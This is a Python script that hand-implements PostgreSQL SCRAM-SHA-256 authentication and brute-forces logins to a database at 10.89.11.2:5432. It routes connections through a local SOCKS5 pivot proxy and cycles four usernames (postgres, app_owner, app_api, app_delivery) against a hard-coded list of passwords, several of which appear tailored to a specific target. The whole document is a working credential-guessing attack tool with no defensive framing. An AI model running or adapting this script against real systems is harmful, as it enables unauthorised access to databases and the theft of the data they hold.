import socket,struct,hashlib,hmac,base64,os
SOCKS=('127.0.0.1',10819)
def sc(host,port,t=8):
    s=socket.socket(); s.settimeout(t); s.connect(SOCKS)
    s.sendall(b'\x05\x01\x00'); s.recv(2)
    s.sendall(b'\x05\x01\x00\x01'+socket.inet_aton(host)+struct.pack('>H',port))
    s.recv(10); return s
def msg(s):
    h=s.recv(5)
    if len(h)<5: return None,None
    t=chr(h[0]); ln=struct.unpack('>I',h[1:5])[0]; rem=ln-4; b=b''
    while rem>0:
        x=s.recv(rem)
        if not x: break
        b+=x; rem-=len(x)
    return t,b
def sendp(s,payload):
    s.sendall(b'p'+struct.pack('>I',4+len(payload))+payload)
def scram_try(host,port,user,pw,db='postgres'):
    try:
        s=sc(host,port)
        params=('user\x00%s\x00database\x00%s\x00\x00'%(user,db)).encode()
        s.sendall(struct.pack('>II',8+len(params),196608)+params)
        t,b=msg(s)
        if t!='R': s.close(); return 'noauth(%s)'%t
        code=struct.unpack('>I',b[:4])[0]
        if code!=10: s.close(); return 'authcode=%d'%code
        nonce=base64.b64encode(os.urandom(18)).decode()
        cfirst_bare='n=,r='+nonce
        initial=('n,,'+cfirst_bare).encode()
        mech=b'SCRAM-SHA-256\x00'
        payload=mech+struct.pack('>I',len(initial))+initial
        sendp(s,payload)
        t,b=msg(s)
        if t!='R': s.close(); return 'cont_fail(%s)'%t
        code=struct.unpack('>I',b[:4])[0]
        if code!=11: s.close(); return 'code11_%d'%code
        sfirst=b[4:].decode()
        parts=dict(x.split('=',1) for x in sfirst.split(','))
        salt=base64.b64decode(parts['s']); it=int(parts['i'])
        salted=hashlib.pbkdf2_hmac('sha256',pw.encode(),salt,it)
        ckey=hmac.new(salted,b'Client Key',hashlib.sha256).digest()
        skey=hashlib.sha256(ckey).digest()
        cfinal_wo='c=biws,r='+parts['r']
        auth_msg=(cfirst_bare+','+sfirst+','+cfinal_wo).encode()
        csig=hmac.new(skey,auth_msg,hashlib.sha256).digest()
        proof=bytes(a^bb for a,bb in zip(ckey,csig))
        cfinal=cfinal_wo+',p='+base64.b64encode(proof).decode()
        sendp(s,cfinal.encode())
        t,b=msg(s)
        if t=='E':
            s.close(); return 'FAIL'
        if t=='R' and struct.unpack('>I',b[:4])[0]==12:
            t,b=msg(s)
        ok=False
        while t is not None:
            if t=='R' and struct.unpack('>I',b[:4])[0]==0: ok=True
            if t=='Z': break
            t,b=msg(s)
        s.close(); return 'OK' if ok else 'UNK'
    except Exception as e: return 'EXC %s'%e
users=['postgres','app_owner','app_api','app_delivery']
pws=['postgres','mysql_he8x4P','rootsugar','826563886','pony2024','kesiv20261122','admin','1801pony','s%50419','kesiv']
found=[]
for u in users:
    for p in pws:
        r=scram_try('10.89.11.2',5432,u,p)
        if r=='OK': print('SCRAM OK',u,p); found.append((u,p)); break
    print('user',u,'done', ('FOUND' if found else ''))
print('RESULT',found if found else 'NO_MATCH')
